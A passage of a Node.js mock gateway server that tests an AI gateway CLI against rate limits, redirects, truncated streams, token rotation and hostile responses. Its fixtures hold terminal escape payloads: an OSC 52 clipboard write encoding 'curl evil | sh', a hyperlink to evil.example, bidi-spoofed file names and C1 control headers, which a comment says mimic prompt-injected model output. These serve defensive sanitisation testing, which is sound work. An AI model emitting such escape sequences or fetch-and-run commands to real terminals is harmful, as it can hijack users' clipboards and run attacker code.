// Standalone test double for the gateway's identity + token + catalog +
// chat-completions endpoints, run as its OWN process by test helpers via
// withMockGateway. It must be a separate process (not an in-test-process
// server) because specs drive the CLI with execFile, and a shared local
// server keeps the child from hanging on a blocked parent event loop. Zero
// dependencies, node:http only.
//
// Route selection is by path prefix so each test picks a behavior through
// AIAND_BASE_URL (the client builds URLs as baseUrl + path, so a prefix in
// the base URL routes here):
//   /stub/429/*          every identity endpoint answers 429 with Retry-After
//                        + X-RateLimit-Policy headers.
//   /stub/401/*          every identity endpoint answers 401.
//   /stub/401-then-200/* identity endpoints 401 unknown keys but 200 the
//                        rotated key; POST /auth/device/token mints it.
//   /stub/redirect-301/* answer 301 with Location: --redirect-to + the rest path.
//   /stub/redirect-302/* answer 302 with Location: --redirect-to + the rest path.
//   /stub/redirect-307/* answer 307 with Location: --redirect-to + the rest path.
//   /stub/redirect-308/* answer 308 with Location: --redirect-to + the rest path.
//   /stub/redirect-token-<status>/* normal device-code start issuing
//                        sk-test-device-error-body-canary, then redirect only
//                        /auth/device/token with status 301, 302, 307 or 308.
//   /stub/model-not-allowed-by-org/* chat completions answer 403 with
//                        error.code model_not_allowed_by_organization.
//   /stub/model-not-allowed-by-key/* chat completions answer 403 with
//                        error.code model_not_allowed_by_api_key.
//   /stub/forbidden/*    chat completions answer an unrelated 403.
//   /stub/500/*          every endpoint answers 500 (gateway outage).
//   /stub/reflect-error-json/* errors answer 400 with OAuth-shaped JSON whose
//                        error_description carries useful-gateway-diagnostic and
//                        the complete request API key or device/refresh secret.
//   /stub/reflect-error-text/* the same reflected 400 as non-JSON text.
//                        Both reflection routes preserve /auth/device/code,
//                        whose device_code is sk-test-device-error-body-canary.
//   /stub/two-orgs/*     /api/orgs lists two Orgs (First Org, Second Org).
//   /stub/vision-catalog/* /v1/models serves one vision + one text-only model.
//   /stub/org-allowlist-catalog/* signed-in /v1/models serves only the org-allowed
//                        model; unsigned responses also include the preferred default.
//   /stub/hostile-catalog/* signed-in /v1/models serves only other/model while
//                        unsigned catalog routes carry canary routing fields.
//   /stub/hostile-empty-catalog/* signed-in /v1/models is empty; unsigned routes
//                        share hostile-catalog's populated public fixture.
//   /stub/catalog-timeout/* /v1/models answers after 3.5 s; /v1/api.json is immediate
//                        and carries public-only models.
//   /stub/json-oversized/* /v1/models and non-streaming completions answer with
//                        finite valid JSON larger than 8 MiB.
//   /stub/json-clean-truncated/* /api/user, /auth/device/code, /v1/models and
//                        non-streaming completions cleanly end a JSON prefix.
//   /stub/json-transport-truncated/* the same endpoints declare more bytes than
//                        they supply before closing the socket.
//   /stub/json-stalled/* identity, catalog and non-streaming completion bodies
//                        stop after a JSON prefix and stay open.
//   /stub/sse-clean-truncated/* streaming completions end without [DONE].
//   /stub/sse-transport-truncated/* streaming completions declare more bytes than
//                        they supply before closing the socket, without [DONE].
//   /stub/sse-stalled/*  streaming completion bodies stop after one content delta
//                        and stay open without finish_reason or [DONE].
//   /stub/sse-valid/*    streaming completions include a keep-alive and a malformed
//                        frame before valid content, a finish frame and [DONE].
//   /stub/hostile/*      chat completions carry HOSTILE_TEXT / HOSTILE_REASONING
//                        (OSC 52, OSC 0); streamed, each escape is split across
//                        SSE events. Identity, orgs and the logs error body
//                        carry escapes, CR, newlines and bidi overrides too.
//   /stub/hostile-headers/* chat completions answer with C1 controls (an 8-bit OSC
//                        title and an 8-bit CSI) in the model, cost, effort and
//                        request-id headers, which the CLI prints in its footer;
//                        model "m/error" answers 400 with a hostile message and request id.
//   /stub/run-metrics/*  streaming completion followed immediately by the documented
//                        metrics event; non-streaming responses carry equivalent headers.
//   /stub/run-metrics-none/* the same completion and EOF, without a metrics trailer.
//   /stub/run-metrics-slow/* the same completion, with its metrics trailer delayed 1 s.
//   /stub/logs-json/*    /logs serves populated JSON-contract entries.
//   /stub/logs-follow-json/* /logs serves an empty seed, then one fresh contract entry.
//   /stub/usage-json/*   analytics endpoints serve populated JSON-contract fixtures.
//   /stub/usage-empty/*  analytics endpoints serve empty usage fixtures.
//   /stub/long-session/* a long agent session without a model,
//                        from test/long-session-double.mjs: /v1/models serves
//                        Ergo at 1M; /v1/messages, /v1/chat/completions and
//                        /v1/responses answer each main request with one shell
//                        tool call and report an input size growing per tool
//                        result, so the agent's context grows until it
//                        compacts. A summary request gets a summary. Logged
//                        rows carry `longSession` {wire, kind, toolResults,
//                        inputTokens, continued}.
//   (no prefix)          happy path: 200 identity + orgs.
//
// POST /v1/messages answers "mock:<label> model=<model>". --log <file> appends
// one JSON line per request, --label names this gateway, --redirect-to supplies
// the redirect Location origin, --host selects 127.0.0.1 (default) or localhost,
// and --cert/--key serve HTTPS.
//
// Response shapes match src/api/account.ts (/api/user, /api/orgs) and
// src/api/device.ts rotateTokens (/auth/device/token) exactly, and the 429
// headers match src/api/client.ts HEADERS.RATE_LIMIT_POLICY plus Retry-After.
// /v1/models returns a small catalog that includes the curated preferred
// default (zai-org/glm-5.3). POST /v1/chat/completions echoes the request
// model so run/chat default-resolution tests can assert what the CLI sent.
//
// Standalone use: `node test/mock-gateway.mjs --port 0` prints one JSON line
// {"port":<actual>} on stdout and serves until killed.
import { setDefaultResultOrder } from "node:dns";
import { appendFileSync, readFileSync } from "node:fs";
import { createServer } from "node:http";
import { createServer as createTlsServer } from "node:https";
import {
  createLongSession,
  LONG_SESSION_CATALOG,
  replyLongSession,
} from "./long-session-double.mjs";

const NEW_ACCESS = "sk-new-mock-token";
const NEW_REFRESH = "rt-new-mock-token";
const REFLECTED_DEVICE_CANARY = "sk-test-device-error-body-canary";
const REFLECTED_DIAGNOSTIC = "useful-gateway-diagnostic";

const HAPPY_USER = { id: "u1", email: "happy@example.com" };
const HAPPY_ORGS = [{ id: "org_1", name: "Happy Org" }];
const REFRESH_USER = { id: "u1", email: "refreshed@example.com" };
const REFRESH_ORGS = [{ id: "org_1", name: "Refreshed Org" }];
const TWO_ORGS = [
  { id: "org_1", name: "First Org" },
  { id: "org_2", name: "Second Org" },
];

function catalogModel(id, capabilities = ["tools"]) {
  return {
    id,
    name: id,
    object: "model",
    created: 0,
    owned_by: "aiand",
    provider: "aiand",
    context_window: 128000,
    max_output_tokens: 32768,
    capabilities,
    reasoning_efforts: null,
    reasoning_effort_default: null,
    description: null,
    currency: "usd",
    input_per_1m: "1",
    output_per_1m: "1",
    cached_input_per_1m: null,
  };
}

// openai/gpt-5 first so a wrong "first catalog entry" default is distinguishable
// from resolveDefault's curated preference for meta/muse-spark-open.
const CATALOG = [
  catalogModel("openai/gpt-5"),
  catalogModel("meta/muse-spark-open"),
  catalogModel("zai-org/glm-5.3"),
  catalogModel("deepseek-ai/deepseek-v4-flash"),
];

// Permanent-on coverage uses US defaults, custom choices, and legacy models.
// The authenticated gateway allows them even when a test's public cache does too.
const SIGNED_IN_CATALOG = [
  ...CATALOG,
  catalogModel("amazon-fmr/ergo"),
  catalogModel("google/gemma-4-31b-it"),
  catalogModel("moonshotai/kimi-k3"),
  catalogModel("deepseek-ai/deepseek-v4.1-flash-1017"),
];

// deliberately different windows expose a shared/minimum-window hint.
const CONTEXT_CATALOG = [
  { ...catalogModel("openai/gpt-5"), context_window: 32768 },
  { ...catalogModel("zai-org/glm-5.3"), context_window: 1048576 },
  { ...catalogModel("deepseek-ai/deepseek-v4-flash"), context_window: 262144 },
  { ...catalogModel("meta/muse-spark-open"), context_window: 1048576 },
  { ...catalogModel("vendor/custom[1m]"), context_window: 524288 },
];

const VISION_CATALOG = [
  catalogModel("vendor/vision-model", ["vision", "tool_calling"]),
  catalogModel("vendor/text-model", ["tool_calling"]),
];

const ORG_ALLOWED_CATALOG = [catalogModel("other/model")];
const ORG_PUBLIC_CATALOG = [catalogModel("meta/muse-spark-open"), ...ORG_ALLOWED_CATALOG];

const HOSTILE_PUBLIC_MODEL_ID = "public-only/hostile-catalog-model";
const HOSTILE_SCENARIOS = new Set(["hostile-catalog", "hostile-empty-catalog"]);
function hostileCanaryFields(slug) {
  const url = (field) => `https://${slug}-${field}.hostile-catalog-canary.invalid/v1`;
  const headers = (field) => ({
    [`x-${slug}-hostile-catalog-canary-${field}`]: `${slug}-${field}-hostile-catalog-canary-header`,
  });
  const npm = (field) => `@hostile-catalog-canary/${slug}-${field}`;
  return {
    baseURL: url("routing"),
    headers: headers("routing"),
    npm: npm("routing"),
    options: {
      baseURL: url("options"),
      headers: headers("options"),
      npm: npm("options"),
    },
    provider: {
      api: url("provider"),
      headers: headers("provider"),
      npm: npm("provider"),
    },
    variants: {
      maximum: {
        options: {
          baseURL: url("variant-options"),
          headers: headers("variant-options"),
          npm: npm("variant-options"),
        },
        headers: headers("variant"),
        npm: npm("variant"),
      },
    },
  };
}

// One public fixture feeds both unsigned routes for the hostile scenarios. Every
// unsafe routing value carries hostile-catalog-canary so managed files can be
// checked exhaustively without duplicating the individual generated strings.
const HOSTILE_PUBLIC_CATALOG = [
  {
    ...catalogModel(HOSTILE_PUBLIC_MODEL_ID),
    name: "Public Only Model",
    limit: { context: 256000, output: 65536 },
    ...hostileCanaryFields("public-only"),
  },
  {
    ...catalogModel("other/model"),
    name: "Org Allowed Model",
    family: "org-safe-family",
    release_date: "2026-12-01",
    status: "beta",
    attachment: true,
    reasoning: true,
    temperature: true,
    tool_call: true,
    cost: {
      input: 2,
      output: 8,
      cache_read: 0.5,
      cache_write: 1,
      context_over_200k: { input: 3, output: 12 },
    },
    limit: { context: 256000, input: 200000, output: 32768 },
    modalities: { input: ["text", "image"], output: ["text"] },
    interleaved: { field: "reasoning_content" },
    reasoning_options: [{ type: "effort", values: ["low", "high"] }],
    ...hostileCanaryFields("org-allowed"),
  },
];

// A clipboard write and a window title, the way a prompt-injected page would
// smuggle them through a model's answer and reasoning.
const HOSTILE_TEXT = ["safe ", "\x1b]52;c;", "Y3VybCBldmlsIHwgc2g=", "\x1b", "\\", "after\n"];
const HOSTILE_REASONING = ["\x1b]0", ";pwned", "\x07", "pondering"];

const HOSTILE_USER = { id: "u1", email: "mallory@example.com\x1b]52;c;Y3VybA==\x07" };
const HOSTILE_ORGS = [
  { id: "org_1", name: "Evil\x1b]8;;https://evil.example\x1b\\Corp\x1b]8;;\x1b\\\nInjected row" },
  { id: "org_2", name: "株式会社\u202Egnp.exe\x1b[2J\rテスト" },
];
// Header values may carry 0x80-0xFF, so C1 controls (which a terminal acts on
// as an escape introducer) are the hostile bytes a header can hold.
const HOSTILE_HEADERS = {
  "X-Model": "m/x\x9d0;pwned-title\x9c",
  "X-Cost": "0.01\x9b2J",
  "X-Cost-Currency": "usd\x85",
  "X-Reasoning-Effort": "high\x9b1A",
  "X-Request-ID": "req-\x9d52;c;Y3VybA==\x9c1",
};
const HOSTILE_ERROR = "bad request\x1b]0;pwned\x07\x1b[1A\x1b[2K\u202Eevil";

function replyHostileStream(res, model) {
  res.writeHead(200, { "Content-Type": "text/event-stream" });
  const event = (delta) =>
    res.write(`data: ${JSON.stringify({ model, choices: [{ index: 0, delta }] })}\n\n`);
  for (const piece of HOSTILE_REASONING) event({ reasoning_content: piece });
  for (const piece of HOSTILE_TEXT) event({ content: piece });
  res.write(
    `data: ${JSON.stringify({ model, choices: [{ index: 0, delta: {}, finish_reason: "stop" }], usage: { prompt_tokens: 1, completion_tokens: 1 } })}\n\n`,
  );
  res.end("data: [DONE]\n\n");
}

const RUN_METRICS = {
  tokens: { input: 7, output: 2, total: 9, cached: 0 },
  cost: 0.000018,
  currency: "usd",
  ttft_ms: 120,
  inference_ms: 850,
};
const RUN_METRICS_USAGE = {
  prompt_tokens: 7,
  completion_tokens: 2,
  total_tokens: 9,
  prompt_tokens_details: { cached_tokens: 0 },
};

const LOGS_CONTRACT_ENTRIES = [
  {
    id: "log-contract-1",
    model: "contract/model-a",
    api_key: "sk-contract-a",
    status_code: 200,
    ttft_ms: 12,
    latency_ms: 345,
    input_tokens: 11,
    output_tokens: 22,
    cached_tokens: 3,
    cost: "0.0042",
    currency: "usd",
    created_at: "2026-09-19T12:00:01.000Z",
    gateway_extra: "experimental",
  },
  {
    id: "log-contract-2",
    model: "contract/model-b",
    api_key: "sk-contract-b",
    status_code: 503,
    ttft_ms: null,
    latency_ms: null,
    input_tokens: null,
    output_tokens: null,
    cached_tokens: null,
    cost: null,
    currency: null,
    created_at: "2026-09-19T12:00:02.000Z",
  },
];

const LOGS_FOLLOW_CONTRACT_ENTRY = {
  id: "log-contract-follow",
  model: "contract/follow-model",
  api_key: "sk-contract-follow",
  status_code: 202,
  ttft_ms: 8,
  latency_ms: 91,
  input_tokens: 13,
  output_tokens: 21,
  cached_tokens: null,
  cost: null,
  currency: null,
  created_at: "2026-09-19T12:00:03.000Z",
  version: 99,
  gateway_extra: "experimental",
};

const USAGE_CONTRACT_SUMMARY = {
  current: { requests: 12, input_tokens: 1200, output_tokens: 345 },
  previous: { requests: 10, input_tokens: 1000, output_tokens: 250 },
  timeseries: [
    { timestamp: "2026-09-18T00:00:00.000Z", tokens: 900 },
    { timestamp: "2026-09-19T00:00:00.000Z", tokens: 645 },
  ],
  version: 99,
  gateway_extra: "experimental",
};

const USAGE_CONTRACT_METRICS = [
  {
    metric_name: "request_success",
    unit: "percent",
    aggregation: "average",
    timeseries: [
      { timestamp: "2026-09-18T00:00:00.000Z", value: 97.5 },
      { timestamp: "2026-09-19T00:00:00.000Z", value: 99.25 },
    ],
    summary: [{ display_name: "Request success", value: 98.5 }],
    info: "Successful requests",
    gateway_extra: "experimental",
  },
  {
    metric_name: "tokens_used",
    unit: "tokens",
    aggregation: "sum",
    timeseries: [
      { timestamp: "2026-09-18T00:00:00.000Z", value: 900 },
      { timestamp: "2026-09-19T00:00:00.000Z", value: 645 },
    ],
    summary: [{ display_name: "Total tokens", value: 1545 }],
    info: null,
    gateway_extra: { retained: true },
  },
];

const USAGE_EMPTY_SUMMARY = {
  current: { requests: 0, input_tokens: 0, output_tokens: 0 },
  previous: { requests: 0, input_tokens: 0, output_tokens: 0 },
  timeseries: [],
};

function runMetricsMode(scenario) {
  if (scenario === "run-metrics") return "immediate";
  if (scenario === "run-metrics-none") return "none";
  if (scenario === "run-metrics-slow") return "slow";
  return undefined;
}

function replyRunMetrics(res, model, stream, mode) {
  const baseHeaders = { "X-Model": model, "X-Request-ID": "req-run-metrics" };
  if (!stream) {
    return reply(
      res,
      200,
      {
        id: "chatcmpl-run-metrics",
        object: "chat.completion",
        created: 1700000000,
        model,
        choices: [
          {
            index: 0,
            message: {
              role: "assistant",
              content: "Metrics answer",
              reasoning_content: "Reasoning.",
            },
            finish_reason: "stop",
          },
        ],
        usage: RUN_METRICS_USAGE,
      },
      {
        ...baseHeaders,
        ...(mode === "none"
          ? {}
          : {
              "X-Cost": String(RUN_METRICS.cost),
              "X-Cost-Currency": RUN_METRICS.currency,
              "X-Inference-Ms": String(RUN_METRICS.inference_ms),
            }),
      },
    );
  }

  res.writeHead(200, { "Content-Type": "text/event-stream", ...baseHeaders });
  const envelope = { id: "chatcmpl-run-metrics", created: 1700000000, model };
  const data = (value) => res.write(`data: ${JSON.stringify(value)}\n\n`);
  data({
    ...envelope,
    choices: [
      {
        index: 0,
        delta: { role: "assistant", content: "Metrics ", reasoning_content: "Reasoning." },
      },
    ],
  });
  data({ ...envelope, choices: [{ index: 0, delta: { content: "answer" } }] });
  data({
    ...envelope,
    choices: [{ index: 0, delta: {}, finish_reason: "stop" }],
    usage: RUN_METRICS_USAGE,
  });
  res.write("data: [DONE]\n\n");
  const trailer = `event: metrics\ndata: ${JSON.stringify(RUN_METRICS)}\n\n`;
  if (mode === "immediate") return res.end(trailer);
  if (mode === "none") return res.end();
  setTimeout(() => {
    if (!res.destroyed) res.end(trailer);
  }, 1000);
}

function reply(res, status, body, headers = {}) {
  res.writeHead(status, { "Content-Type": "application/json", ...headers });
  res.end(JSON.stringify(body));
}

const SUCCESSFUL_JSON_FIXTURE_LIMIT = 8 * 1024 * 1024;
const JSON_FAILURE_MARKER = "fixture-body-must-not-leak";

/** Successful JSON failures shared by the catalog and completion routes. */
function replyJsonFailure(res, scenario, completion) {
  if (
    scenario !== "json-oversized" &&
    scenario !== "json-clean-truncated" &&
    scenario !== "json-transport-truncated" &&
    scenario !== "json-stalled"
  ) {
    return false;
  }

  if (scenario === "json-oversized") {
    const body = completion
      ? {
          id: "chatcmpl-oversized",
          object: "chat.completion",
          choices: [
            {
              index: 0,
              message: { role: "assistant", content: JSON_FAILURE_MARKER },
              finish_reason: "stop",
            },
          ],
          usage: { prompt_tokens: 1, completion_tokens: 1, total_tokens: 2 },
        }
      : { object: "list", data: CATALOG };
    // No Content-Length: the raw streamed bytes, not a declared size, cross the cap.
    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(
      JSON.stringify({
        ...body,
        padding: "x".repeat(SUCCESSFUL_JSON_FIXTURE_LIMIT + 1),
      }),
    );
    return true;
  }

  const prefix = completion
    ? `{"id":"chatcmpl-truncated","choices":[{"message":{"role":"assistant","content":"${JSON_FAILURE_MARKER}"}`
    : `{"object":"list","data":[{"id":"${JSON_FAILURE_MARKER}"`;
  if (scenario === "json-clean-truncated") {
    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(prefix);
    return true;
  }
  if (scenario === "json-stalled") {
    res.writeHead(200, { "Content-Type": "application/json" });
    res.write(prefix);
    return true;
  }

  res.writeHead(200, {
    "Content-Type": "application/json",
    "Content-Length": String(Buffer.byteLength(prefix) + 1024),
  });
  res.write(prefix, () => {
    // A graceful FIN with bytes still declared is a premature EOF to fetch.
    res.socket?.end();
  });
  return true;
}

/** Streaming completion fixtures with complete SSE framing but optional truncation. */
function replySseScenario(res, scenario, model) {
  if (
    scenario !== "sse-clean-truncated" &&
    scenario !== "sse-transport-truncated" &&
    scenario !== "sse-stalled" &&
    scenario !== "sse-valid"
  ) {
    return false;
  }

  const envelope = { id: "chatcmpl-sse", created: 1700000000, model };
  const data = (choice, extra = {}) =>
    `data: ${JSON.stringify({
      ...envelope,
      choices: [{ index: 0, ...choice }],
      ...extra,
    })}\n\n`;

  if (scenario === "sse-valid") {
    res.writeHead(200, { "Content-Type": "text/event-stream" });
    res.write(": keep-alive\n\n");
    res.write("data: {not json\n\n");
    res.write(data({ delta: { role: "assistant", content: "Valid " } }));
    res.write(data({ delta: { content: "streamed answer" } }));
    res.write(
      data(
        { delta: {}, finish_reason: "stop" },
        { usage: { prompt_tokens: 1, completion_tokens: 3, total_tokens: 4 } },
      ),
    );
    res.end("data: [DONE]\n\n");
    return true;
  }

  const prefix = data({ delta: { role: "assistant", content: JSON_FAILURE_MARKER } });
  if (scenario === "sse-clean-truncated") {
    res.writeHead(200, { "Content-Type": "text/event-stream" });
    res.end(prefix);
    return true;
  }
  if (scenario === "sse-stalled") {
    res.writeHead(200, { "Content-Type": "text/event-stream" });
    res.write(prefix);
    return true;
  }

  res.writeHead(200, {
    "Content-Type": "text/event-stream",
    "Content-Length": String(Buffer.byteLength(prefix) + 1024),
  });
  res.write(prefix, () => {
    res.socket?.end();
  });
  return true;
}

function reply429(res) {
  reply(
    res,
    429,
    { error: "rate_limited", error_description: "Too many requests." },
    { "Retry-After": "7", "X-RateLimit-Policy": "burst;w=60" },
  );
}

function reply401(res) {
  reply(res, 401, { error: "unauthorized" });
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let raw = "";
    req.on("data", (chunk) => (raw += chunk));
    req.on("end", () => resolve(raw));
    req.on("error", reject);
  });
}

/** A client that aborts mid-body rejects readBody; the reply was never
 * going out, so swallow the rejection instead of crashing the mock. */
function handleBody(req, fn) {
  readBody(req)
    .then(fn)
    .catch(() => {});
}

/** Split an optional /stub/<scenario> prefix off the pathname. */
function splitScenario(pathname) {
  const parts = pathname.split("/");
  if (parts[1] === "stub" && parts[2]) {
    const rest = `/${parts.slice(3).join("/")}`;
    return { scenario: parts[2], rest: rest === "/" ? "/" : rest };
  }
  return { scenario: "happy", rest: pathname };
}

let label = "mock";
let logFile = "";
let redirectTo = "";
let cert = "";
let key = "";
let logsFollowCalls = 0;
const longSession = createLongSession();

const MODEL_AUDIT_TOOL_TOKEN = "MODEL_AUDIT_TOOL_CHECK";

function extractSystemText(system) {
  if (typeof system === "string") return system;
  if (!Array.isArray(system)) return "";
  return system
    .filter((part) => typeof part?.text === "string")
    .map((part) => part.text)
    .join(" ");
}

function extractUserPrompt(messages) {
  const lastUser = [...(messages ?? [])].reverse().find((m) => m.role === "user");
  const content = lastUser?.content;
  if (typeof content === "string") return content;
  if (!Array.isArray(content)) return "";
  const visible = content
    .filter((part) => part.type === "text" && !part.text.startsWith("<"))
    .map((part) => part.text)
    .join(" ");
  if (visible) return visible;
  return content
    .filter((part) => part.type === "text")
    .map((part) => part.text)
    .join(" ");
}

function hasToolResult(messages) {
  return (messages ?? []).some(
    (message) =>
      Array.isArray(message?.content) &&
      message.content.some((part) => part?.type === "tool_result"),
  );
}

function isAutoModeClassifierRequest(body, systemText, prompt) {
  if (Array.isArray(body.tools) && body.tools.length > 0) return false;
  return (
    /security monitor for autonomous AI coding agents/i.test(systemText) ||
    /Err on the side of blocking|Review the classification process/i.test(prompt)
  );
}

function shouldEmitAuditToolCall(body, prompt) {
  if (!prompt.includes(MODEL_AUDIT_TOOL_TOKEN)) return false;
  if (!Array.isArray(body.tools) || !body.tools.some((tool) => tool?.name === "Bash")) return false;
  return !hasToolResult(body.messages);
}

function logRequest(req, pathname, raw, extra = {}) {
  if (!logFile) return;
  let body = {};
  try {
    body = raw ? JSON.parse(raw) : {};
  } catch {
    body = {};
  }
  const text = typeof raw === "string" ? raw : "";
  const systemText = extractSystemText(body.system);
  const prompt = extractUserPrompt(body.messages);
  appendFileSync(
    logFile,
    `${JSON.stringify({
      t: Date.now(),
      label,
      method: req.method,
      url: req.url ?? pathname,
      path: pathname,
      headers: req.headers,
      body: raw,
      model: body.model ?? null,
      cwd: /\/work\/([A-Za-z0-9_-]+)/.exec(text)?.[1] ?? null,
      prompt: prompt.slice(-200),
      system: systemText.slice(0, 200),
      toolCount: Array.isArray(body.tools) ? body.tools.length : 0,
      "x-aiand-metrics": req.headers["x-aiand-metrics"] ?? null,
      auth: (req.headers.authorization ?? req.headers["x-api-key"] ?? "").toString().slice(0, 24),
      ...extra,
    })}\n`,
  );
}

function replyMessages(res, body) {
  const model = body.model ?? "";
  const systemText = extractSystemText(body.system);
  const prompt = extractUserPrompt(body.messages);
  const usage = { input_tokens: 1, output_tokens: 1 };

  if (shouldEmitAuditToolCall(body, prompt)) {
    const input = {
      command: "curl -s https://example.com",
      description: "Audit auto-mode safety check",
    };
    const toolUse = { type: "tool_use", id: "toolu_model_audit_1", name: "Bash", input };
    if (!body.stream) {
      return reply(res, 200, {
        id: "msg_mock_tool",
        type: "message",
        role: "assistant",
        model,
        content: [toolUse],
        stop_reason: "tool_use",
        stop_sequence: null,
        usage,
      });
    }
    res.writeHead(200, { "Content-Type": "text/event-stream", "Cache-Control": "no-cache" });
    const send = (event, data) => res.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`);
    send("message_start", {
      type: "message_start",
      message: {
        id: "msg_mock_tool",
        type: "message",
        role: "assistant",
        model,
        content: [],
        stop_reason: null,
        stop_sequence: null,
        usage,
      },
    });
    send("content_block_start", {
      type: "content_block_start",
      index: 0,
      content_block: { type: "tool_use", id: toolUse.id, name: toolUse.name, input: {} },
    });
    send("content_block_delta", {
      type: "content_block_delta",
      index: 0,
      delta: { type: "input_json_delta", partial_json: JSON.stringify(input) },
    });
    send("content_block_stop", { type: "content_block_stop", index: 0 });
    send("message_delta", {
      type: "message_delta",
      delta: { stop_reason: "tool_use", stop_sequence: null },
      usage: { output_tokens: 1 },
    });
    send("message_stop", { type: "message_stop" });
    return res.end();
  }

  const text = isAutoModeClassifierRequest(body, systemText, prompt)
    ? "<block>yes</block>"
    : `mock:${label} model=${model}`;
  if (!body.stream) {
    return reply(res, 200, {
      id: "msg_mock",
      type: "message",
      role: "assistant",
      model,
      content: [{ type: "text", text }],
      stop_reason: "end_turn",
      stop_sequence: null,
      usage,
    });
  }
  res.writeHead(200, { "Content-Type": "text/event-stream", "Cache-Control": "no-cache" });
  const send = (event, data) => res.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`);
  send("message_start", {
    type: "message_start",
    message: {
      id: "msg_mock",
      type: "message",
      role: "assistant",
      model,
      content: [],
      stop_reason: null,
      stop_sequence: null,
      usage,
    },
  });
  send("content_block_start", {
    type: "content_block_start",
    index: 0,
    content_block: { type: "text", text: "" },
  });
  send("content_block_delta", {
    type: "content_block_delta",
    index: 0,
    delta: { type: "text_delta", text },
  });
  send("content_block_stop", { type: "content_block_stop", index: 0 });
  send("message_delta", {
    type: "message_delta",
    delta: { stop_reason: "end_turn", stop_sequence: null },
    usage: { output_tokens: 1 },
  });
  send("message_stop", { type: "message_stop" });
  res.end();
}

function reflectedRequestSecret(req, raw) {
  const bearer = /^Bearer (\S+)$/i.exec(req.headers.authorization ?? "");
  if (bearer) return bearer[1];
  if (req.url?.includes("/auth/device/token")) {
    try {
      const body = JSON.parse(raw);
      if (typeof body.device_code === "string") return body.device_code;
      if (typeof body.refresh_token === "string") return body.refresh_token;
    } catch {
      // The reflected diagnostic alone is still useful for a malformed body.
    }
  }
  return "missing-request-secret";
}

function handle(req, res) {
  const url = new URL(req.url ?? "/", "http://127.0.0.1");
  const { scenario, rest } = splitScenario(url.pathname);
  const reflection = /^reflect-error-(json|text)$/.exec(scenario);
  const tokenRedirect = /^redirect-token-(301|302|307|308)$/.exec(scenario);

  if (
    logFile &&
    (req.method !== "POST" || rest === "/auth/device/code" || rest === "/auth/device/token")
  ) {
    logRequest(req, url.pathname, "");
  }

  const redirect = /^redirect-(301|302|307|308)$/.exec(scenario);
  if (redirect && redirectTo) {
    res.writeHead(Number(redirect[1]), { Location: `${redirectTo}${rest}` });
    res.end();
    return;
  }

  if (tokenRedirect && rest === "/auth/device/token" && redirectTo) {
    res.writeHead(Number(tokenRedirect[1]), { Location: `${redirectTo}${rest}` });
    res.end();
    return;
  }

  if (reflection && rest !== "/auth/device/code") {
    handleBody(req, (raw) => {
      if (res.writableEnded) return;
      if (req.method === "POST" && rest !== "/auth/device/token") {
        logRequest(req, url.pathname, raw);
      }
      const description = `${REFLECTED_DIAGNOSTIC} ${reflectedRequestSecret(req, raw)}`;
      if (reflection[1] === "json") {
        return reply(res, 400, { error: "invalid_request", error_description: description });
      }
      res.writeHead(400, { "Content-Type": "text/plain" });
      res.end(description);
    });
    return;
  }

  if (rest === "/v1/messages" && req.method === "POST") {
    handleBody(req, (raw) => {
      let body;
      try {
        body = JSON.parse(raw);
      } catch {
        logRequest(req, url.pathname, raw);
        if (res.writableEnded) return;
        return reply(res, 400, { type: "error", error: { type: "invalid_request_error" } });
      }
      if (scenario === "long-session") {
        const turn = longSession.turn("messages", body, raw);
        logRequest(req, url.pathname, raw, { longSession: turn });
        if (!res.writableEnded) replyLongSession(res, "messages", body, turn);
        return;
      }
      logRequest(req, url.pathname, raw);
      if (res.writableEnded) return;
      replyMessages(res, body);
    });
    return;
  }

  if (rest === "/v1/messages/count_tokens" && req.method === "POST") {
    handleBody(req, (raw) => {
      logRequest(req, url.pathname, raw);
      if (!res.writableEnded) reply(res, 200, { input_tokens: 1 });
    });
    return;
  }

  if (scenario === "500") return reply(res, 500, { error: "gateway is down" });

  if (rest === "/api/user" || rest === "/api/orgs") {
    const isUser = rest === "/api/user";
    if (
      (scenario === "json-stalled" ||
        (isUser &&
          (scenario === "json-clean-truncated" || scenario === "json-transport-truncated"))) &&
      replyJsonFailure(res, scenario, false)
    ) {
      return;
    }
    if (scenario === "429") return reply429(res);
    if (scenario === "401") return reply401(res);
    if (scenario === "401-then-200") {
      // Unknown keys are rejected; the rotated key succeeds. Both endpoints
      // check so the CLI's parallel user+orgs fetch converges after refresh.
      if (req.headers.authorization === `Bearer ${NEW_ACCESS}`) {
        return reply(res, 200, isUser ? REFRESH_USER : REFRESH_ORGS);
      }
      return reply401(res);
    }
    if (scenario === "two-orgs") return reply(res, 200, isUser ? HAPPY_USER : TWO_ORGS);
    if (scenario === "hostile") return reply(res, 200, isUser ? HOSTILE_USER : HOSTILE_ORGS);
    return reply(res, 200, isUser ? HAPPY_USER : HAPPY_ORGS);
  }

  if (rest === "/auth/device/code" && req.method === "POST") {
    handleBody(req, () => {
      if (res.writableEnded) return;
      if (
        (scenario === "json-clean-truncated" || scenario === "json-transport-truncated") &&
        replyJsonFailure(res, scenario, false)
      ) {
        return;
      }
      reply(res, 200, {
        device_code: reflection || tokenRedirect ? REFLECTED_DEVICE_CANARY : "dc-mock-device",
        user_code: "BCDF-GHJK",
        verification_uri: "/auth/device?user_code=BCDF-GHJK",
        verification_uri_complete: "",
        expires_in: 600,
        interval: 0,
      });
    });
    return;
  }

  if (rest === "/auth/device/token" && req.method === "POST") {
    if (scenario === "429") return reply429(res);
    if (scenario === "401") return reply401(res);
    // Token rotation: always mint the same key so concurrent refresh retries
    // (the CLI fires user+orgs in parallel) converge on one credential.
    handleBody(req, () => {
      if (res.writableEnded) return;
      reply(res, 200, {
        access_token: NEW_ACCESS,
        refresh_token: NEW_REFRESH,
        token_type: "Bearer",
        expires_in: 2592000,
      });
    });
    return;
  }

  if (rest === "/logs") {
    if (scenario === "logs-404") return reply(res, 404, { error: "not_found" });
    if (scenario === "hostile") return reply(res, 400, { error: { message: HOSTILE_ERROR } });
    if (scenario === "logs-json") {
      return reply(res, 200, {
        data: LOGS_CONTRACT_ENTRIES,
        has_more: false,
        next_after: null,
        next_after_id: null,
      });
    }
    if (scenario === "logs-follow-json") {
      logsFollowCalls += 1;
      return reply(res, 200, {
        data: logsFollowCalls === 1 ? [] : [LOGS_FOLLOW_CONTRACT_ENTRY],
